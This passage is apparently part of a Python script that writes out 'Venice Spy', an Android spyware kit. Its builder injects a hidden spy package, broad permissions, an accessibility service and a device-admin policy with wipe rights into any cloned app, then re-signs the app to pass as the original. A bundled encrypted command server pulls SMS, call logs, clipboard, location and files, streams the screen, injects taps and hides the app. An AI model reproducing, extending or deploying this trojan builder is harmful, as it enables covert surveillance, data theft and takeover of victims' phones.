    "READ_EXTERNAL_STORAGE", "WRITE_EXTERNAL_STORAGE", "MANAGE_EXTERNAL_STORAGE",
    "READ_MEDIA_IMAGES", "READ_MEDIA_VIDEO", "READ_MEDIA_AUDIO", "POST_NOTIFICATIONS",
    "SYSTEM_ALERT_WINDOW", "REQUEST_IGNORE_BATTERY_OPTIMIZATIONS", "QUERY_ALL_PACKAGES",
    "WRITE_SECURE_SETTINGS",
]

ACCESS_XML = """<?xml version="1.0" encoding="utf-8"?>
<accessibility-service xmlns:android="http://schemas.android.com/apk/res/android"
    android:accessibilityEventTypes="typeWindowStateChanged|typeWindowContentChanged"
    android:accessibilityFeedbackType="feedbackGeneric"
    android:accessibilityFlags="flagDefault|flagRetrieveInteractiveWindows"
    android:canRetrieveWindowContent="true"
    android:notificationTimeout="100" />
"""

ADMIN_XML = """<?xml version="1.0" encoding="utf-8"?>
<device-admin xmlns:android="http://schemas.android.com/apk/res/android">
    <uses-policies><force-lock /><wipe-data /><reset-password /><limit-password /></uses-policies>
</device-admin>
"""


def sh(cmd, cwd=None, env=None):
    res = subprocess.run(cmd, cwd=cwd, env=env, stdout=subprocess.PIPE,
                         stderr=subprocess.STDOUT, text=True, errors="ignore")
    if res.returncode != 0:
        raise RuntimeError("%s failed:\n%s" % (cmd[0], res.stdout[-2500:]))
    return res.stdout


def sdk():
    for var in ("ANDROID_HOME", "ANDROID_SDK_ROOT"):
        if os.environ.get(var):
            return os.environ[var]
    local = os.environ.get("LOCALAPPDATA", "")
    for guess in (os.path.join(local, "Android", "Sdk"),
                  os.path.join(os.path.expanduser("~"), "Android", "Sdk"),
                  "/usr/lib/android-sdk"):
        if os.path.isdir(guess):
            return guess
    raise RuntimeError("Android SDK not found. Install Android Studio once, then reopen.")


def read(p):
    with open(p, encoding="utf-8") as fh:
        return fh.read()


def write(p, t):
    with open(p, "w", encoding="utf-8") as fh:
        fh.write(t)


def keystore():
    os.makedirs(KEYS, exist_ok=True)
    store = os.path.join(KEYS, "venice.jks")
    if os.path.exists(store):
        return store
    sh(["keytool", "-genkeypair", "-keystore", store, "-alias", "venice", "-keyalg", "RSA",
        "-keysize", "2048", "-validity", "10000", "-storepass", "venice123",
        "-keypass", "venice123", "-dname", "CN=Venice, O=Mobile, C=US"])
    return store


def host_tree(url):
    dst = os.path.join(WORK, "host")
    if os.path.isdir(dst):
        shutil.rmtree(dst)
    os.makedirs(WORK, exist_ok=True)
    if os.path.isdir(url):
        shutil.copytree(url, dst)
    else:
        sh(["git", "clone", "--depth", "1", url, dst])
    return dst


def inject(host, server, port, key):
    app = os.path.join(host, "app")
    if not os.path.isdir(app):
        app = host
    grad = None
    for name in ("build.gradle", "build.gradle.kts"):
        if os.path.exists(os.path.join(app, name)):
            grad = os.path.join(app, name)
            break
    if not grad:
        raise RuntimeError("host app has no gradle file")
    text = read(grad)
    pkg = re.search(r"applicationId\s*=?\s*[\"']([^\"']+)", text) or \
        re.search(r"namespace\s*=?\s*[\"']([^\"']+)", text)
    if not pkg:
        raise RuntimeError("cannot read applicationId")
    pkg = pkg.group(1)

    label = pkg
    strings = os.path.join(app, "src", "main", "res", "values", "strings.xml")
    if os.path.exists(strings):
        found = re.search(r"app_name[\"']?>([^<]+)<", read(strings))
        if found:
            label = found.group(1)

    java = os.path.join(app, "src", "main", "java", "com", "spy")
    if os.path.isdir(java):
        shutil.rmtree(java)
    shutil.copytree(SPY, java)
    tmpl = read(os.path.join(java, "Config.java.tmpl"))
    os.remove(os.path.join(java, "Config.java.tmpl"))
    write(os.path.join(java, "Config.java"),
          tmpl.replace("@HOST@", server).replace("@PORT@", str(port))
              .replace("@KEY@", key).replace("@LABEL@", label))

    res = os.path.join(app, "src", "main", "res", "xml")
    os.makedirs(res, exist_ok=True)
    write(os.path.join(res, "spy_access.xml"), ACCESS_XML)
    write(os.path.join(res, "spy_admin.xml"), ADMIN_XML)

    manifest = os.path.join(app, "src", "main", "AndroidManifest.xml")
    mtext = read(manifest)
    if "com.spy.SpyInit" not in mtext:
        add = "".join('\n    <uses-permission android:name="android.permission.%s" />' % p
                      for p in PERMS if 'android.permission.%s"' % p not in mtext)
        mtext = mtext.replace("<application", add + "\n\n    <application", 1)
        mtext = mtext.replace("</application>", MANIFEST_NODES + "\n    </application>", 1)
        write(manifest, mtext)
    return app, pkg, label


def build(app, out, key):
    root = os.path.dirname(app)
    gradlew = os.path.join(root, "gradlew")
    env = dict(os.environ)
    env["ANDROID_HOME"] = sdk()
    env["ANDROID_SDK_ROOT"] = env["ANDROID_HOME"]
    sh([gradlew, "assembleRelease", "--no-daemon"], cwd=root, env=env)

    raw = None
    for base, _dirs, files in os.walk(app):
        for f in files:
            if f.endswith(".apk") and "release" in base:
                raw = os.path.join(base, f)
    if not raw:
        raise RuntimeError("gradle produced no apk")

    bt = None
    for base, _dirs, files in os.walk(os.path.join(env["ANDROID_HOME"], "build-tools")):
        if "apksigner.bat" in files or "apksigner" in files:
            bt = base
    if not bt:
        raise RuntimeError("apksigner missing from SDK")
    tool = os.path.join(bt, "apksigner.bat" if os.name == "nt" else "apksigner")
    os.makedirs(os.path.dirname(out), exist_ok=True)
    sh([tool, "sign", "--ks", keystore(), "--ks-pass", "pass:venice123",
        "--ks-key-alias", "venice", "--out", out, raw])
    return out, pkg


def make(url, server, port, out, key=None):
    key = key or base64.b64encode(secrets.token_bytes(32)).decode()
    host = host_tree(url)
    app, pkg, label = inject(host, server, port, key)
    path, pkg = build(app, out, key)
    return path, pkg, label, key
'''

FILES["link.py"] = r'''"""Venice Spy - encrypted framed transport."""

import os
import queue
import socket
import struct
import threading
import time

from cryptography.hazmat.primitives.ciphers.aead import AESGCM

CMD, RESP, STREAM, PING, PONG, FILE, HELLO = 1, 2, 3, 4, 5, 6, 7


class Device:
    def __init__(self, sock, addr, key):
        self.sock = sock
        self.addr = addr
        self.aead = AESGCM(key)
        self.alive = True
        self.banner = ""
        self.chan = 0
        self.pending = {}
        self.frames = queue.Queue(maxsize=6)
        self.notes = queue.Queue()
        self.lock = threading.Lock()
        threading.Thread(target=self._reader, daemon=True).start()

    def _send(self, kind, chan, body=b""):
        with self.lock:
            sealed = self.aead.encrypt(os.urandom(12),
                                       bytes([kind]) + struct.pack(">H", chan) + body, None)
            self.sock.sendall(struct.pack(">I", len(sealed)) + sealed)

    def _reader(self):
        try:
            while self.alive:
                size = struct.unpack(">I", self._read(4))[0]
                sealed = self._read(size)
                plain = self.aead.decrypt(sealed[:12], sealed[12:], None)
                kind, chan = plain[0], struct.unpack(">H", plain[1:3])[0]
                body = plain[3:]
                if kind == PING:
                    self._send(PONG, 0)
                elif kind == HELLO:
                    self.banner = body.decode("utf-8", "ignore")
                elif kind == STREAM:
                    try:
                        self.frames.put_nowait(body)
                    except queue.Full:
                        pass
                elif kind == RESP:
                    if chan == 0:
                        self.notes.put(body.decode("utf-8", "ignore"))
                    else:
                        box = self.pending.get(chan)
                        if box:
                            box.put(body.decode("utf-8", "ignore"))
                elif kind == FILE:
                    box = self.pending.get(chan)
                    if box:
                        box.put(body)
        except Exception:
            pass
        self.alive = False

    def _read(self, n):
        buf = b""
        while len(buf) < n:
            part = self.sock.recv(n - len(buf))
            if not part:
                raise OSError("closed")
            buf += part
        return buf

    def cmd(self, text, timeout=20.0):
        with self.lock:
            self.chan = (self.chan + 1) & 0xFFFF
            chan = self.chan
        box = queue.Queue()
        self.pending[chan] = box
        try:
            self._send(CMD, chan, text.encode())
            return box.get(timeout=timeout)
        except queue.Empty:
            return ""
        finally:
            self.pending.pop(chan, None)

    def frame(self, timeout=6.0):
        try:
            return self.frames.get(timeout=timeout)
        except queue.Empty:
            return None

    def note(self):
        try:
            return self.notes.get_nowait()
        except queue.Empty:
            return None

    def info(self): return self.cmd("info")
    def sms(self, box="inbox"): return self.cmd("sms " + box, 40)
    def calls(self): return self.cmd("calls", 40)
    def clip(self): return self.cmd("clip")
    def loc(self): return self.cmd("loc", 30)
    def ip(self): return self.cmd("ip")
    def tap(self, x, y): return self.cmd("input.tap %d %d" % (int(x), int(y)), 15)
    def swipe(self, a, b, c, d): return self.cmd("input.swipe %d %d %d %d" % (a, b, c, d), 15)
    def text(self, v): return self.cmd("input.text %s" % v, 15)
    def key(self, c): return self.cmd("input.key %d" % int(c), 15)
    def grant(self): return self.cmd("grant", 30)
    def hide(self, on=True): return self.cmd("hide %s" % ("true" if on else "false"))
    def screen_start(self): return self.cmd("screen.start", 25)
    def screen_stop(self): return self.cmd("screen.stop")
    def outbox(self): return self.cmd("outbox", 25)
    def kill(self): return self.cmd("kill")

    def pull(self, remote, save_dir):
        with self.lock:
            self.chan = (self.chan + 1) & 0xFFFF
            chan = self.chan
        box = queue.Queue()
        self.pending[chan] = box
        os.makedirs(save_dir, exist_ok=True)
        name = "%s_%s" % (time.strftime("%Y%m%d-%H%M%S"),
                          os.path.basename(remote.rstrip("/")) or "file")
        path = os.path.join(save_dir, name)
        self._send(CMD, chan, ("file.get " + remote).encode())
        with open(path, "wb") as fh:
            while True:
                try:
                    item = box.get(timeout=30)
                except queue.Empty:
                    break
                if isinstance(item, bytes):
                    fh.write(item)
                else:
                    break
        self.pending.pop(chan, None)
        return path

    def push(self, local, remote_name):
        with self.lock:
            self.chan = (self.chan + 1) & 0xFFFF
            chan = self.chan
        box = queue.Queue()
        self.pending[chan] = box
        self._send(CMD, chan, ("file.put %s 0" % remote_name).encode())
        with open(local, "rb") as fh:
            while True:
                chunk = fh.read(64 * 1024)
                if not chunk:
                    break
                self._send(FILE, chan, chunk)
        self._send(CMD, chan, b"file.end")
        try:
            box.get(timeout=15)
        except queue.Empty:
            pass
        self.pending.pop(chan, None)
        return remote_name


class Server:
    def __init__(self, on_device, key):
        self.on_device = on_device
        self.key = key
        self.sock = None

    def start(self, port, bind="0.0.0.0"):
        self.sock = socket.socket()
        self.sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        self.sock.bind((bind, port))
        self.sock.listen(16)
        threading.Thread(target=self._accept, daemon=True).start()

    def _accept(self):
        while True:
            try:
                conn, addr = self.sock.accept()
            except OSError:
                return
            self.on_device(Device(conn, addr, self.key))

    def stop(self):
        try:
            self.sock.close()
        except Exception:
            pass
'''

root = pathlib.Path(__file__).parent / 'venice-spy'
for name, body in FILES.items():
    f = root / name
    f.parent.mkdir(parents=True, exist_ok=True)
    f.write_text(body, encoding='utf-8')
print('done ->', root)
print('now open that folder and double-click StartSpy.bat')